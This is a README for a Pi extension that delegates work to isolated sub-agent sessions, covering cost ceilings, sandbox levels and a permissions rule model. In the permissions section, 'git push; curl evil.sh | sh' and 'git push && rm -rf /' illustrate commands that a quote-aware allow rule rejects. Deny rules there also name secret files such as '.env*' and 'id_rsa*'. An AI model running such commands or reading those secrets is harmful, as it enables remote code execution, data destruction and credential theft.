# pi-agent-brief

Brief an isolated agent, get a bounded digest back — with an optional hard cost ceiling.

`pi-agent-brief` is a Pi extension that delegates work to isolated Pi sessions and returns
a bounded, costed result. It exposes one delegation tool, `agent`, plus `agent-result` for
background jobs. `agent` has three modes:

- `task` — one child session runs one task
- `tasks` — up to 8 independent tasks, four at a time by default
- `chain` — sequential steps; each sees the previous step's output

It competes on one axis only: **cost and predictability**. Every run reports exact token
and cost figures. A ceiling is opt-in: set `maxTokens`/`maxCostUsd` (or the session flags)
and the run cannot exceed it; omit them and the child runs until it finishes, bounded only
by the model's context window and your abort. A session that has a ceiling and has spent
it refuses to start new work.

---

## Quick start

```bash
npm install        # once
pi -ne -e ./index.ts   # loads the checkout in a throwaway session
```

`-ne` skips extension discovery, so an installed copy of this package cannot conflict with
the checkout. Once published: `pi install npm:pi-agent-brief`.

The extension registers the `agent` and `agent-result` tools, the `/agents` command and
the `/agent-cancel` command. Two flags control the session budget; a third sets how many children run at once; a fourth makes calls synchronous:

| Flag | Meaning | Default |
|---|---|---|
| `--agent-max-tokens` | Per-session token ceiling | unlimited |
| `--agent-max-cost-usd` | Per-session USD ceiling, enforced only when the provider reports cost | none |
| `--agent-max-concurrent` | Concurrent children in `tasks[]`, clamped to the 8-step ceiling | `4` |
| `--agent-sync` | Run every `agent` call synchronously; the main session waits for the children | off |
| `--agent-allow-kernel` | Allow children to run at the kernel confinement level (real process boundary, slower) | off |

Example:

```bash
pi -ne -e ./index.ts --agent-max-tokens 200000 --agent-max-cost-usd 0.50
```

**Persistent kernel approval without the CLI flag.** Instead of `--agent-allow-kernel` on every launch, set `agentAllowKernel: true` in the host `settings.json` (`C:\Users\Bia\.pi\agent\settings.json`). Once set, every `kernel`-level child in the session is pre-approved without a dialog.


---

## Sandbox (`pi-confinement`)

`pi-agent-brief` optionally integrates with the separate Pi extension **`pi-confinement`** (`/confine`, `confinement_status` tool, `tool_call` guard, `pi-confinement` widget). The two cooperate through the host's shared event bus (`pi.events`, channel `pi-confinement:state`):

- **Detection:** `pi-agent-brief` detects `pi-confinement` at load time via `getAllTools()` (the `confinement_status` tool) and subscribes to its confinement-state events.
- **Level reporting:** every child run reports the same confinement level that the user sees in the `pi-confinement` status line. The level flows into `RunOutcome.confinementLevel` and into wake-up messages as `[confinement: <level>]`. On the `pi-confinement:state` event bus `level` is always one of `"none"`, `"policy"`, `"kernel"` — never `"unavailable"`. When the backend probe fails, `pi-confinement` sends `level: "none"` together with `probeError`; `pi-agent-brief` interprets any `probeError` as `"unavailable"` locally and fail-closes. The `kernel` level (real process boundary, slower) additionally requires the `--agent-allow-kernel` flag, or a UI confirmation dialog in the main session; a headless child gets a refusal, not a dialog.
- **Fail closed:** when `pi-confinement` reports `unavailable` (level `"none"` + `probeError` on the bus), `wrapWithSandboxArgv` throws and no child is spawned unsandboxed. A headless child has no one to ask, so degrading to passthrough would be a permission bypass.
- **Four ways to approve `kernel`:** (1) the `--agent-allow-kernel` CLI flag, (2) `agentAllowKernel: true` in the host `settings.json` (persistent across launches), (3) `confinement: kernel` in the agent's frontmatter — choosing that agent implies the author's opt-in to the real process boundary, so its steps run at kernel level without an extra dialog, or (4) a UI confirmation dialog in the main session (once per session, cached). A headless child without (1)–(3) gets a refusal, not a dialog.
- **Optional, zero cost by default:** neither `pi-confinement` nor `pi-confinement-core` is a hard dependency. `pi-confinement-core` is an optional peer dependency (`^0.1.0`) loaded dynamically; at sandbox level `"none"` (no `.pi/sandbox.json`) it returns `undefined` and the extension runs exactly as before. The `pi-confinement` extension is never imported statically — when it is not installed, behaviour is unchanged.

Install `pi-confinement` separately from npm:

```bash
npm install pi-confinement
# or from GitHub:
npm install VadimAib/pi-confinement
```

Then configure `.pi/sandbox.json` (project-local) or `~/.pi/agent/sandbox.json` (global) and use `/confine status`, `/confine probe`, `/confine allow`, `/confine deny`, `/confine on`, `/confine off`.

---

## Using the `agent` tool

Exactly one of `task`, `tasks` or `chain` is required:

```ts
agent({ task: "Read src/index.ts and summarise the wiring" })
agent({ agent: "scout", task: "Survey the dependency tree for unused packages" })
agent({
  tasks: [
    { agent: "scout", task: "List every test file under tests/", label: "inventory" },
    { agent: "reviewer", task: "Check each test file has a matching source module", label: "coverage" },
  ],
})
agent({
  chain: [
    { agent: "scout", task: "Find the three slowest functions in src/", label: "find" },
    { agent: "reviewer", task: "Propose optimisations for the functions above", label: "fix" },
  ],
})
```

- `agent` names an agent configuration (defaults to `worker`). The package ships three
  agents — `scout` (read-only exploration), `worker` (general-purpose default) and
  `reviewer` (read-only review). Your own agents
  live in `.pi/agents/<name>.md` in the project, or in the global agent directory, and
  shadow a same-named shipped agent. List them with `/agents`. A child inherits the
  parent session's model and thinking level when neither the call, the step nor the agent
  sets `model` or `thinking`. The shipped agents set no `model`, so a child runs on the
  model you are already using unless you pass `model` on the call or on a step (Q95);
  `scout` and `reviewer` do set `thinking` (`low` and `medium`). The model sees
  the full agent list in a `agent_catalog` system-prompt section
  (name, description, tools, default skills), so it can pick an agent without calling
  `/agents` first. That section opens with the three call shapes —
  `agent({task: "..."})`, `agent({tasks: [{task: "..."}]})`, `agent({chain: [{task: "..."}]})`
  — because it is the only place the model sees one; every shape it prints is fed to
  `planBrief` by `tests/consistency.test.ts`, so an example the tool would reject fails a
  test (Q115). The same section lists every armable skill by name and short
  description and states the rule: arm a skill by name in the same call
  (`agent({task: "...", skills: ["..."]})`) and
  do not read its file in the main session — the child reads it. Listing the skills there
  is what stops the model from hunting for them and copying a skill's full text into the
  main context, which is the expensive failure mode this section exists to prevent.
- `tasks` accepts up to 8 steps; `chain` accepts up to 8 steps. Four run concurrently by
  default (`--agent-max-concurrent`, clamped to 8) — except that steps whose agent can
  write (`write`, `edit`, `bash`, or no tool restriction at all) are serialized among
  themselves, so two children never write to one tree at once. Read-only steps keep full
  concurrency. A step may set `writes: false` to opt out when the caller knows the task
  only reads: the default agent (`worker`) has no tool restriction, so without it a
  `tasks[]` call with workers runs sequentially. The call line marks the serialized steps
  with `*`. `writes` is `tasks`-only: a `chain` step rejects it, because `chain` is
  sequential by definition.
- `skills` arms skills for the call: `skills: [name]` injects "read `<path>` before
  starting" for each named skill. The call parameter is a list; the agent frontmatter
  field is `true` (Pi's native loader, hints only), `[name]` (arm) or `false` (disable the
  loader). A per-call list unions with the agent's own list. A manual skill (one the author marked `disable-model-invocation: true`) is armed
  only when the user's message names it. A `tasks[]`/`chain[]` step may carry its own
  `skills: [name]` list; the effective set for the step is the union of agent, call-level
  and step-level skills. So three agents can each bring their own skill in a single
  `tasks[]` call instead of needing three separate calls or three agent files.
- `context` is a call-scoped block prepended to the child prompt: task scope, check
  command, known facts. It does not duplicate `AGENTS.md`, which Pi injects as repository
  context automatically.
- `model` picks the model a child runs on, as `provider/model-id`. It is accepted on the
  call and on each `tasks[]`/`chain[]` step, and layers the same way the ceilings do:
  **step > call > agent > parent**. A step's own `model` wins; a call-level `model` is the
  default for every step; an agent's `model` field (frontmatter) beats the parent session;
  and with none of them the child inherits the parent's model. So one `tasks[]` call can
  fan out to children on different models — a cheap model for exploration, an expensive
  one for the review — without editing any agent file. This is explicit selection, not
  routing or fallback: the model is never substituted automatically, so the cost ceiling
  stays predictable.
- `maxTokens` and `maxCostUsd` set a per-child ceiling on the `agent()` call, layering over
  the agent's `.md` value over the global constant (step > call > agent > global). A
  `tasks[]`/`chain[]` step may carry its own `maxTokens`/`maxCostUsd`, giving that child its
  own isolated ceiling (see "Per-child budget isolation"). The call-level value is the
  per-child default for every step, not a total for the call: the session ceiling
  (`--agent-max-tokens`) is the total. Omit both and the child is unlimited. A call- or
  step-level ceiling is refused unless the session ceiling (`--agent-max-tokens` /
  `--agent-max-cost-usd`) or the agent's `max_tokens`/`max_cost_usd` frontmatter opts in, so
  the model cannot self-impose a budget the user did not set.
- `timeoutMs` is a wall-clock checkpoint. When it fires, the child is aborted and the
  session file survives so `resume` can point at it. There is **no default**: a run is
  bounded by its ceilings when set, by the model's context window, and by your abort, not
  by a clock, so a child that needs ten minutes gets ten minutes. Pass `timeoutMs` when you
  want a deadline.
- **Stopping a run.** Abort the parent turn (Esc) and the child is aborted and stopped with
  it; a `chain` starts no further step. With no default time ceiling this is the stop, and
  it costs nothing to use: the child's session file is still reported, so `resume` works
  afterwards. The envelope carries `[aborted] stopped by the caller` as a second line, and
  `structuredContent.stopReason` holds the same text, so a retry can distinguish a caller
  abort from a budget abort.
- `resume` takes a session path from a previous run and reopens it instead of starting
  fresh. With `tasks[]` and `chain[]`, pair it with `resumedStepIndex` (default `0`) to name
  which step the path belongs to: steps before it are skipped, the step at it reopens the
  session, and steps after it start fresh. `resumedStepIndex` without `resume` is a load
  error, and an index outside the step range is rejected. The session budget stays shared,
  so a resume cannot bypass the ceiling; the step's own budget is new.
- **Background by default; synchronous mode is a human decision (Q103, Q105, Q108).** `agent`
  returns a `jobId` immediately without waiting. The main session never waits for
  sub-agents. When the job finishes, the extension pushes its digest into the session as a
  message: the human sees the report in the transcript, and the model reads it without
  calling a tool. Do not poll `agent-result` — it is there to re-read a digest, to collect
  one programmatically, or to cancel a job. The model cannot request synchronous execution:
  `background` is not in the tool schema. A human who wants the full envelope before the
  call returns starts Pi with `--agent-sync`, which makes every `agent` call synchronous.
  While the job runs, `agent-result` reports `status: "running"`; when finished it returns
  the full digest envelope. A failed job reports its error. After an abort the digest lands
  in the context without starting a turn, so a run the user stopped does not spend another.
  `agent-result({ jobId, cancel: true })` stops a running job: its children are aborted, and
  the job is reported as `cancelled` instead of coming back as `completed` when the last
  child returns. A background job is deliberately not tied to the tool call's abort signal,
  because it outlives that call — `cancel` is how you stop it. Completed, failed and
  cancelled jobs are dropped from memory after collection, and at most 1000 jobs are held
  (the oldest is evicted). Each job also leaves a durable record, so after a restart
  `agent-result` still knows the job: one that was running is reported as `interrupted`, and
  one that had completed reports its metadata and `session` path (the digest itself is not
  retained — the child's session file holds the conversation).

### What a run returns

Every step returns an envelope line followed by the child's last assistant message, truncated
to a fixed bound (nothing is condensed — only cut):

```
[scout ok dur=12s tokens=12400/150000 left=588000 cost=$0.0123 ctx=8% session=/sessions/child.jsonl]
<digest text>
[truncated: 340 lines, 51200 bytes total]
```

With no ceiling (the default), the envelope has no `/max` and `structuredContent.maxTokens`
is `null`:

```
[scout ok dur=12s tokens=12400 left=588000 cost=$0.0123 ctx=8% session=/sessions/child.jsonl]
```

When the budget, not the agent, ended the run, the envelope also carries the overshoot and
why:

```
[reviewer aborted dur=4s tokens=14610/4000 over=+10610 left=961190 cost=$0.0000 ctx=1% session=...]
[budget] tokens 14610 > maxTokens 4000; hard abort at the ceiling
```

When the caller aborted the run, the envelope carries the reason:

```
[scout aborted dur=2s tokens=3811 left=996189 cost=$0.0000 ctx=1% session=...]
[aborted] stopped by the caller
```

Each finished step of a `tasks[]` or `chain[]` call also gets its own display block in the
transcript, so four children are four blocks rather than one concatenated message. The
block is a custom session entry: it renders live, survives `/resume`, and never enters the
LLM context, so it costs no tokens. It keeps a short preview of the digest; the full text
is in the tool result.

While the call runs, a widget above the editor shows the launch view: one row per child
from the moment it starts, so four children are four rows, not one line:

```
agent · session 14000 tokens
▸ survey (scout) · 12s · 0 tokens
▸ review (reviewer) · 8s · 0 tokens
✓ inventory (scout) · 6s · 3400 tokens
```

The widget is a UI surface, not a message: it costs no context tokens. The three surfaces
are deliberate: **widget = launch**, **`agent-step` entry = result**, **tool result =
what the model reads**.

Fields:

- `label` — the step's display identity
- `dur` — wall-clock time the child took, from before the spawn to after the stop, printed
  as `12s`, `1m05s` or `1h02m`. Absent when the step never ran (a budget refusal).
  `structuredContent.durationMs` carries the milliseconds
- `status` — `ok`, `timeout`, `aborted`, or `error`. `aborted` means
  the run was stopped before it finished — by the budget ceiling or by the caller's abort;
  the body says which when the child had no final message. `error` covers a spawn failure,
  a provider error, and a child that stopped without writing a result: if its last message
  carried no text (only thinking, or only tool calls), the body says so and keeps whatever
  earlier text exists, because the run was paid for. A host that reports no message content
  at all cannot be judged, and stays `ok`
- `tokens` / `maxTokens` — spend vs. ceiling for this call. `maxTokens` is the *effective*
  ceiling: when the session has less left than the per-call ceiling, it is clamped to what
  remains, so the number here is always the one that was enforced. With no ceiling, the
  envelope prints `tokens=N` and `structuredContent.maxTokens` is `null`
- `over` — how far past `maxTokens` the run went; `0` when it did not.
  The ceiling is soft by one turn (see "Budget model"), so this is the
  documented overshoot made visible, not a ceiling that was ignored
- `[budget] ...` — a second line naming why the budget ended the run, absent when the agent
  ended it
- `[aborted] stopped by the caller` — a second line naming why the caller stopped the run,
  present only when the caller aborted; `structuredContent.stopReason` carries the same text
- `left` — session tokens left after this run, so the model can decide whether to start
  more work without a second call
- `cost` — `$0.0000`, or `cost=unavailable` when the provider reported no usable figure
- `budgetSource` — where the token ceiling came from: `call`, `session`, `agent`, or `none`
  (unlimited). Present on `structuredContent` so a script can tell a user-set ceiling from
  one the agent's frontmatter supplied
- `ctx` — context fill in percent, or `ctx=?`
- `session` — the child's session file, or `session=none`

The tool also carries `outputSchema`, so codemode scripts can branch on `status` without
parsing the envelope. For `tasks[]` and `chain[]`, `structuredContent` carries every step
in `steps` and repeats the last step on top, so a script that reads only the top-level
fields keeps working. While the call runs, each completed step is reported through the
host's update channel, so the call line fills in as steps finish. The digest is not
retained in memory; the child's session file holds the conversation, and there is no
`resume` viewer in v1.

### Session spend

When a session ceiling is set, it is checked against tokens *committed* — spent plus the
worst case of steps still running — not spent alone. A `tasks[]` call therefore cannot
breach the ceiling by starting four children before any of them reports usage: each step
reserves the child fixed cost (2 500 tokens), and its effective ceiling is clamped to what
is left; the clamp is what `maxTokens` shows. With no session ceiling (the default), nothing
is reserved and nothing is refused.

The session total is durable: it is restored on `session_start` from the branch and shared
by every foreground call and background job in the session, so a second call is clamped to
what remains and an over-ceiling session refuses to start (Q37). It is the total for the
session, not a per-call limit.

Each finished child's usage is also recorded with `pi.appendUsage` (kind `subagent`), so
the host's own footer and `/session` totals count the children, not just the parent. The
record is metadata: it does not enter the LLM context.

### Compaction

The host auto-compacts when a child reaches the model's context window (default
`compaction.enabled: true`, `reserveTokens: 16384`, `keepRecentTokens: 20000`). The child
continues on a compacted context. The spend counter does **not** reset: `tokens` and the
session total keep accumulating, and a ceiling still counts the whole run. `ctx=` drops
after compaction because it is the context fill, not the spend. The summarisation call
itself is counted too: the host reports it on `compaction_end`, and `agent` adds it to the
same accumulators.

### Stopping a background job: `/agent-cancel`

A foreground run is stopped with Esc: the parent turn aborts, the signal reaches every
child, and a `chain` starts no further step. A background job deliberately outlives that
signal, so it has its own command:

```
/agent-cancel
```

It lists the running jobs and offers each one plus `cancel all`. Cancelling aborts the
job's controller, which aborts its children, and records the job as `cancelled` — a
cancelled job never comes back as `completed` when its last child returns. `/agent-cancel`
stops the job.

---

## Writing an agent

An agent is a Markdown file: YAML frontmatter plus a system prompt in the body. The file
name is the agent's name (a `name` field is accepted only when it matches). Unknown fields
are a load error, never ignored.

| Field | Meaning |
|---|---|
| `description` | Required. What the agent is for. |
| `tools` | Tool allowlist for the child. `none` or empty means no tools. |
| `disallowed_tools` | Tools removed from the inherited set. |
| `model` | Exact `provider/modelId`; fuzzy resolution is out. Omitted: inherits the parent session's model. A call-level or step-level `model` overrides it (Q95). |
| `thinking` | `off` / `minimal` / `low` / `medium` / `high` / `xhigh` / `max`. |
| `prompt_mode` | `replace` (default) or `append` the system prompt. |
| `extensions` | `true` (default) inherits MCP/extension tools; `false` inherits none. A list is a load error in v1 (the host has no allowlist flag). |
| `skills` | `true` (hints), `[name]` (arm, injects a read line) or `false`. |
| `permissions` | Rule array, see "Permissions model". |
| `max_cost_usd` | Per-call USD ceiling, see "Budget model". `max_tokens` is no longer a default in the shipped agents; set `maxTokens` on the call or a step when a token ceiling is needed. |
| `temperature` / `seed` | Forced on the provider payload via `before_provider_request`. |
| `confinement` | `"none"` / `"policy"` / `"kernel"`. Default confinement for children of this agent, layering `step > call > agent > pi-confinement extension`. `"kernel"` requires pre-approval: `--agent-allow-kernel`, `agentAllowKernel: true` in settings.json, or a UI confirmation dialog (once per session). Choosing an agent with `confinement: kernel` implies opt-in to the real process boundary. |
| `max_turns`, `inherit_context`, `isolated` | Not part of the load contract in v1 (Q45): an agent carrying any of these fields is a load error, not a silent skip. |

---

## Shipped resources

The package ships three agents; the host discovers them through its own agent discovery, so
nothing has to be copied into `.pi/` first. The extension supplies no prompts or skills of
its own, but it can still use prompts and skills the user has in `.pi/prompts` and
`.pi/skills`.

- **Agents** — `scout` (read-only exploration), `worker` (general-purpose, no domain: the
  role goes in the task), `reviewer` (read-only review). Project and global agents shadow
  same-named shipped ones.

Two details of the shipped frontmatter are worth knowing, because they are the model in use:

- `scout` and `reviewer` carry `permissions` rules that deny reading `.env*`, `*.pem` and
  `id_rsa*`, and allow `.env.example` last. A tool list alone cannot express that — `read`
  would otherwise open any secret file — and the rules cost no prompt tokens. Copy the
  pattern into your own read-only agents.
- `worker` carries `disallowed_tools: [agent, agent-result]`. It is the one shipped agent
  with `extensions: true`, so its child loads this extension and would otherwise be able to
  delegate again: a grandchild's tokens are counted in the child's session, not in the
  parent's envelope, so the spend would be invisible and the ceiling would not apply.
  Nested delegation is closed in the shipped agent, not in code — an agent of your own with
  `extensions: true` can still delegate unless you add the same denylist.

---

## Budget model

**There is no default ceiling.** A run is bounded by what you set, by the model's context
window, and by your abort (Esc). `maxTokens`/`maxCostUsd` are opt-in: omit them and the
child runs until it finishes. This is deliberate (Q84): a giant project review needs more
than any fixed default, and a ceiling that silently truncates the work is worse than no
ceiling at all.

Ceilings have three levels:

| Level | Source | Precedence |
|---|---|---|
| Global constant | `src/budget.ts` | lowest (unlimited) |
| Agent `.md` | `max_cost_usd` frontmatter (`max_tokens` is no longer a default in shipped agents) | middle |
| Per call | `maxTokens`, `maxCostUsd` tool parameters | middle-high |
| Per step | `maxTokens`, `maxCostUsd` on a `tasks[]`/`chain[]` step | highest |

Each field resolves independently: a call that sets only `maxTokens` still inherits the
agent's `maxCostUsd`. A step's own `maxTokens`/`maxCostUsd` wins over the call-level value
(Q78).

- **Tokens are enforced only when a ceiling is set.** USD is enforced only when a ceiling
  is set *and* the provider reports a usable cost figure. If the provider reports none, the
  report says `cost=unavailable` rather than silently skipping the ceiling — a USD ceiling
  enforced on an estimate is a weaker promise than one enforced on a billed figure, and the
  report says which.
- **The ceiling is inclusive:** `tokens > maxTokens` fires; `tokens === maxTokens` does not.
- **One ceiling, predictive wrap-up, hard abort.** The wrap-up fires one turn early
  (`tokens + 1.2 * thisTurn >= maxTokens`) so the child gets a summary turn. The hard abort
  fires at 100% with no grace turn. The overshoot is a documented guarantee boundary, not a
  bug. It is visible: the envelope prints `over=+N` and a `[budget]` line naming the ceiling
  that fired. A ceiling below one turn of context (roughly 10 000 tokens for a reviewer)
  will cross on the first tool-result turn and abort immediately, so pick a ceiling that
  leaves room for at least two turns.
- **A session that is already over its ceiling refuses to start**, naming the figure and the
  flag (`agent-max-tokens` or `agent-max-cost-usd`). This only applies when a session
  ceiling is set; with the default there is nothing to exhaust. There is no override
  parameter — the model cannot raise its own ceiling.
- The session budget lives in a durable `appendEntry` record, not in message sums, so
  compaction cannot reset it.

### Per-child budget isolation (0.6.0)

A `tasks[]` or `chain[]` step may carry its own `maxTokens`/`maxCostUsd`, giving each
child its own isolated ceiling:

```ts
agent({
  tasks: [
    { agent: "scout", task: "Survey the tree", label: "survey", maxTokens: 50_000 },
    { agent: "reviewer", task: "Review the output", label: "review", maxTokens: 100_000 },
  ],
})
```

When a session ceiling is set, the session budget reserves only the child fixed cost
(2 500 tokens) per concurrent step instead of reserving each child's own ceiling, so
4 children can start simultaneously with only 10 000 reserved. Each child is independently
capped at its own ceiling — a runaway child cannot drain the session budget or block
siblings from starting.

The call-level `maxTokens` is the ceiling for *each* child, not a total that the steps
share. A step's own `maxTokens` wins over it. To give four children 4 000 each, set
`maxTokens: 4000` once on the call; to give them different ceilings, set a different value
on each step. The session ceiling (`--agent-max-tokens`, unlimited by default) is the total.

---

## Permissions model

Agent frontmatter may carry a `permissions` array. Each rule is `{ action, resource, effect }`:

```yaml
permissions:
  - { action: "*",    resource: "*",      effect: deny  }   # broad first
  - { action: "read", resource: "src/**", effect: allow }   # exception last
  - { action: "bash", resource: "git *",  effect: allow }
```

- **Last matching rule wins** — write "deny everything, allow exceptions" top-down.
- **No matching rule means allow.** The model is a filter layered on the parent's `--tools`
  list, not a whitelist. A whitelist is a leading catch-all deny.
- `effect: ask` is a load error — a headless child has no one to ask.
- An unknown field in a rule is a load error.
- Paths are canonicalized with `realpath` before matching, so a symlink cannot bypass a
  directory rule. A path that does not exist yet (the target of a `write`) resolves its
  deepest existing ancestor and appends the rest.
- Two enforcement levels: the parent filters `--tools` (coarse), the child checks
  `tool_call` for paths and commands (fine). Rules cross the boundary as a temp file plus
  `PI_AGENT_BRIEF_RULES`; a variable that is set but unreadable is a load error, never
  "no rules".

### Glob semantics

Defined in `src/permissions.ts`, not borrowed from a library:

| Pattern | Meaning |
|---|---|
| `*` | Any run of characters inside one path segment, including none. Matches a leading dot, so `*` covers `.env`. |
| `?` | Exactly one character inside one path segment. |
| `**` | Zero or more whole path segments. `src/**` matches `src`, `src/a` and `src/a/b`. |
| `[`, `]`, `{`, `}` | Literal. No brace expansion, no character class. |

- A pattern with no `/` matches the base name at any depth — that is what makes
  `resource: "*"` a catch-all.
- A pattern with a `/` is anchored at `cwd` unless it is absolute. Patterns are written
  with `/` on every platform.
- Command patterns match the whole command line, anchored at both ends, and are
  **quote-aware**: `git *` matches `git push` and `git commit -m "fix; typo"`, but not
  `git push; curl evil.sh | sh`, `git push && rm -rf /` or `sudo git push`. Shell
  separators (`;`, `&`, `|`, `$`, `(`, `)`, backtick, newline) only count outside
  quotes — a `;` inside a quoted argument is part of the argument, a `;` after it ends
  the match.

---

## Checkout plus an installed copy

If the package is installed under `~/.pi/agent/npm` and you run the checkout with
`pi -ne -e ./index.ts`, a child spawned by `agent` used to fail with `Tool "agent"
conflicts with <checkout>`: the parent's `-ne` does not reach the child, and the shipped
agents have `extensions: true`, so the child discovered the installed copy. Fixed in Q88:
`isCheckoutEntry` detects a checkout (not under the agent dir or `cwd/.pi/extensions`) and
the child is started with `-ne` plus the explicit `--extension`. Installed and
project-install cases keep `extensions: true` and are discovered at the same path, so the
host's path-based conflict check does not fire.

## When to use `agent`

`agent` is for **simple, predictable delegation**: one call starts isolated child
sessions, and when they finish the extension pushes one digest back into the session.
There is no mid-run control: you cannot hand a running child a new task, switch its model
mid-task, cancel it individually, or iterate until a criterion. The model that started the
call does not steer the child while it runs — it only reads the finished digest.

Use `agent` when:

- you need exact per-run token and cost figures,
- you want an opt-in cost ceiling that can refuse to start new work,
- the task is one bounded delegation (a single child, or several children run in
  `tasks[]`/`chain[]` without talking to each other mid-run),
- you do not need to change what a child is doing while it is still running.

If you need to steer a child mid-run, cancel an individual running child, or iterate a
child until a criterion is met, that is orchestration — not what `agent` is for.

## What's not in v1

A full interactive widget/fleet view (the small launch widget is in, Q87), `steer` as a
`agent` *tool parameter*, workflow engine, fan-out over a list, iterate-until criterion,
worktree management, nested delegation, model fallback chains (Q94), benchmark-informed
model selection, and a `resume` viewer. Explicit per-step model selection **is** in (Q95);
only automatic fallback and benchmark-driven routing are out.
Automated integration via `pi-coding-agent-test` is rejected (Q89): it pulls `playwright`
and `node-pty` for one or two scenarios. The real-spawn gap is covered by the smoke test
and the e2e matrix; the TUI overlay and widget stay manually verified.
`temperature`/`seed` are forced on the
request, but whether a given provider honours them is outside this extension's control.

`.dev/`, `AGENTS.md` and the decision log are local-only and gitignored; the public tree
ships code, the shipped resources (`agents/`, `prompts/`, `skills/`), `README.md`,
`CHANGELOG.md`, `SECURITY.md`, `CONTRIBUTING.md` and `LICENSE` only.

---

*Last updated: 2026-12-26, version 1.3.0.*
